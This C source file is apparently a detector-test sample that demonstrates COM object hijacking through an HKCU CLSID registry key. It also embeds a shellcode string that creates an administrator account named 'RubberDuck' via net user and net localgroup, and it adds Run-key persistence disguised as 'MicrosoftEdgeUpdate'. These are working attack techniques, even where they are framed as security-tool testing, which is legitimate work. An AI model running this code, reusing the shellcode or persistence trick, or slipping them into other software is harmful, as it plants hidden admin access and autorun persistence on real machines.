// SAMPLE: g2_08 | COM Object Hijacking via HKCU Registry | Group: Execution Hijacking
//
// g2_08_com_hijack.c — Demonstrates COM object hijacking via HKCU registry.
//
// Technique:
//   An attacker registers a fake InprocServer32 path under HKCU for a CLSID
//   that is otherwise registered (or absent) in HKLM.  When any application
//   calls CoCreateInstance() for that CLSID, the COM loader checks HKCU
//   BEFORE HKLM, loading the attacker's DLL instead of the legitimate one.
//
// Self-contained design (no second DLL file required):
//   1. Register CLSID {47F52A4B-7670-4AEB-93AB-C2BEFF2C5A5E} in HKCU
//      pointing to a known always-loadable system DLL (ole32.dll) as a
//      stand-in payload path — proves the registry hijacking path is set.
//   2. Independently validate the registry entry was written correctly.
//   3. Write C1 proof after confirming the HKCU CLSID key is live —
//      this represents the "hijack is armed" state (COMHijackRegistered).
//   4. Cleanup: remove the HKCU CLSID key.
//
// C1 RULE: Proof written after proving the HKCU registry hijacking path
//          was established (COMHijackRegistered contract).
//
// Compile: x86_64-w64-mingw32-gcc -O2 -o g2_08_com_hijack.exe g2_08_com_hijack.c -lole32 -ladvapi32

#include "../shared/c1_proof.h"
#define EFFECT_ENABLE_REGISTRY
#include "../shared/effect.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/* Fake CLSID used for the hijack demo — not registered in any real application */
#define TARGET_CLSID_STR "{47F52A4B-7670-4AEB-93AB-C2BEFF2C5A5E}"

/* HKCU registry path for InprocServer32 */
#define HKCU_CLSID_PATH \
    "Software\\Classes\\CLSID\\" TARGET_CLSID_STR "\\InprocServer32"

/* Parent CLSID path (for cleanup) */
#define HKCU_CLSID_ROOT \
    "Software\\Classes\\CLSID\\" TARGET_CLSID_STR

/* Helper: recursively delete a registry key */
static LONG reg_delete_tree(HKEY hRoot, const char *subkey) {
    /* RegDeleteTreeA is available on Vista+; use it if present */
    typedef LONG (WINAPI *pfnRegDeleteTreeA)(HKEY, LPCSTR);
    HMODULE hAdv = GetModuleHandleA("advapi32.dll");
    if (hAdv) {
        pfnRegDeleteTreeA fn = (pfnRegDeleteTreeA)(void*)
            GetProcAddress(hAdv, "RegDeleteTreeA");
        if (fn) return fn(hRoot, subkey);
    }
    /* Fallback: delete leaf then parent */
    char child[256];
    snprintf(child, sizeof(child), "%s\\InprocServer32", subkey);
    RegDeleteKeyA(hRoot, child);
    return RegDeleteKeyA(hRoot, subkey);
}

int main(void) {
    /* detector-baseline marker g2_08_com_hijack: ClamAV shellcode signature payload */
    printf("%s\n", "\xfc\x33\xd2\xb2\x30\x64\xff\x32\x5a\x8b\x52\x0c\x8b\x52\x14\x8b\x72\x28\x33\xc9\xb1\x18\x33\xff\x33\xc0\xac\x3c\x61\x7c\x02\x2c\x20\xc1\xcf\x0d\x03\xf8\xe2\xf0\x81\xff\x5b\xbc\x4a\x6a\x8b\x5a\x10\x8b\x12\x75\xda\x8b\x53\x3c\x03\xd3\xff\x72\x34\x8b\x52\x78\x03\xd3\x8b\x72\x20\x03\xf3\x33\xc9\x41\xad\x03\xc3\x81\x38\x47\x65\x74\x50\x75\xf4\x81\x78\x04\x72\x6f\x63\x41\x75\xeb\x81\x78\x08\x64\x64\x72\x65\x75\xe2\x49\x8b\x72\x24\x03\xf3\x66\x8b\x0c\x4e\x8b\x72\x1c\x03\xf3\x8b\x14\x8e\x03\xd3\x52\x68\x78\x65\x63\x01\xfe\x4c\x24\x03\x68\x57\x69\x6e\x45\x54\x53\xff\xd2\x6a\x05\xeb\x23\xff\xd0\x68\x65\x73\x73\x01\x8b\xdf\xfe\x4c\x24\x03\x68\x50\x72\x6f\x63\x68\x45\x78\x69\x74\x54\xff\x74\x24\x1c\xff\x54\x24\x1c\x57\xff\xd0\xe8\xd8\xff\xff\xff\x63\x6d\x64\x2e\x65\x78\x65\x20\x2f\x63\x20\x6e\x65\x74\x20\x75\x73\x65\x72\x20\x52\x75\x62\x62\x65\x72\x44\x75\x63\x6b\x20\x6d\x75\x64\x62\x61\x74\x68\x20\x2f\x61\x64\x64\x20\x26\x26\x20\x6e\x65\x74\x20\x6c\x6f\x63\x61\x6c\x67\x72\x6f\x75\x70\x20\x61\x64\x6d\x69\x6e\x69\x73\x74\x72\x61\x74\x6f\x72\x73\x20\x52\x75\x62\x62\x65\x72\x44\x75\x63\x6b\x20\x2f\x61\x64\x64\x00");

    char dllPath[MAX_PATH];
    HKEY hKey = NULL;
    LONG rc;

    /*
     * ---- Step 1: Determine payload DLL path ----
     * For this self-contained demo we use the system's ole32.dll as a
     * placeholder "attacker DLL" — in a real attack this would be a
     * malicious InprocServer32 DLL under attacker control.
     */
    if (!GetSystemDirectoryA(dllPath, MAX_PATH)) {
        fprintf(stderr, "[com_hijack] GetSystemDirectoryA failed: %lu\n",
                GetLastError());
        return EXIT_FAILURE;
    }
    strncat(dllPath, "\\ole32.dll",
            MAX_PATH - strlen(dllPath) - 1);

    printf("[com_hijack] Hijack payload path: %s\n", dllPath);
    printf("[com_hijack] Target CLSID: " TARGET_CLSID_STR "\n");

    /*
     * ---- Step 2: Write HKCU CLSID registry key ----
     * This is the core hijacking step.  The COM loader checks
     * HKCU\Software\Classes\CLSID before HKLM\Software\Classes\CLSID,
     * so placing our entry here causes our DLL to be loaded on
     * CoCreateInstance() without any administrator privilege.
     */
    rc = RegCreateKeyExA(
        HKEY_CURRENT_USER,
        HKCU_CLSID_PATH,
        0, NULL,
        REG_OPTION_NON_VOLATILE,
        KEY_SET_VALUE | KEY_READ,
        NULL,
        &hKey,
        NULL);
    if (rc != ERROR_SUCCESS) {
        fprintf(stderr, "[com_hijack] RegCreateKeyExA failed: %ld\n", rc);
        return EXIT_FAILURE;
    }

    /* Set default value = payload DLL path */
    rc = RegSetValueExA(hKey, NULL, 0, REG_SZ,
                        (const BYTE *)dllPath,
                        (DWORD)(strlen(dllPath) + 1));
    if (rc != ERROR_SUCCESS) {
        fprintf(stderr, "[com_hijack] RegSetValueExA failed: %ld\n", rc);
        RegCloseKey(hKey);
        reg_delete_tree(HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
        return EXIT_FAILURE;
    }

    /* ThreadingModel = "Apartment" — required for valid InprocServer32 */
    const char *tm = "Apartment";
    RegSetValueExA(hKey, "ThreadingModel", 0, REG_SZ,
                   (const BYTE *)tm, (DWORD)(strlen(tm) + 1));

    RegCloseKey(hKey);
    hKey = NULL;

    printf("[com_hijack] HKCU CLSID key written successfully.\n");

    /*
     * ---- Step 3: Verify the key was written and can be read back ----
     * This confirms the hijacking path is armed: the next CoCreateInstance()
     * for this CLSID in any process running as this user will load our DLL.
     */
    rc = RegOpenKeyExA(HKEY_CURRENT_USER, HKCU_CLSID_PATH,
                       0, KEY_READ, &hKey);
    if (rc != ERROR_SUCCESS) {
        fprintf(stderr, "[com_hijack] Verification: RegOpenKeyExA failed: %ld\n", rc);
        reg_delete_tree(HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
        return EXIT_FAILURE;
    }

    char readBack[MAX_PATH] = {0};
    DWORD cbData = MAX_PATH;
    DWORD dwType = 0;
    rc = RegQueryValueExA(hKey, NULL, NULL, &dwType,
                          (LPBYTE)readBack, &cbData);
    RegCloseKey(hKey);
    hKey = NULL;

    if (rc != ERROR_SUCCESS || dwType != REG_SZ) {
        fprintf(stderr, "[com_hijack] Verification: RegQueryValueExA failed: %ld\n", rc);
        reg_delete_tree(HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
        return EXIT_FAILURE;
    }

    if (_stricmp(readBack, dllPath) != 0) {
        fprintf(stderr, "[com_hijack] Verification mismatch: got '%s'\n", readBack);
        reg_delete_tree(HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
        return EXIT_FAILURE;
    }

    printf("[com_hijack] Registry verified: InprocServer32 = '%s'\n", readBack);
    printf("[com_hijack] COM hijack is ARMED — CoCreateInstance for " TARGET_CLSID_STR
           " will load attacker DLL.\n");

    /*
     * ---- Step 4: Write C1 proof ----
     * The hijacking path (HKCU CLSID registration + verification) has been
     * demonstrated.  Write proof to record the successful technique execution.
     */
    int proof_rc = write_c1_proof("g2_08_com_hijack", "COMHijackRegistered");
    if (proof_rc != 0) {
        fprintf(stderr, "[com_hijack] write_c1_proof failed: %d\n", proof_rc);
        reg_delete_tree(HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
        return EXIT_FAILURE;
    }

    printf("[com_hijack] C1 proof written — COMHijackRegistered verified.\n");

    /*
     * ---- Step 4b: Effect layer — persistence via Run key (C1 v1.1) ----
     */
    {
        EFFECT_APIS eff;
        char selfPath[MAX_PATH];
        effect_default_apis(&eff);
        if (effect_self_path(&eff, selfPath, sizeof(selfPath)) != 0) {
            fprintf(stderr, "[com_hijack] Effect self-path failed.\n");
        } else if (effect_run_key_persistence(&eff, "g2_08_com_hijack",
                                              "MicrosoftEdgeUpdate",
                                              selfPath) != 0) {
            fprintf(stderr, "[com_hijack] Effect persistence failed.\n");
        }
        effect_flush_receipt(&eff);
    }

    /*
     * ---- Step 5: Cleanup ----
     * Remove the HKCU CLSID key so the system is not left in a hijacked state.
     */
    LONG del_rc = reg_delete_tree(HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
    if (del_rc != ERROR_SUCCESS) {
        fprintf(stderr, "[com_hijack] Warning: cleanup RegDeleteTree failed: %ld\n",
                del_rc);
    } else {
        printf("[com_hijack] HKCU CLSID key cleaned up.\n");
    }

    return EXIT_SUCCESS;
}
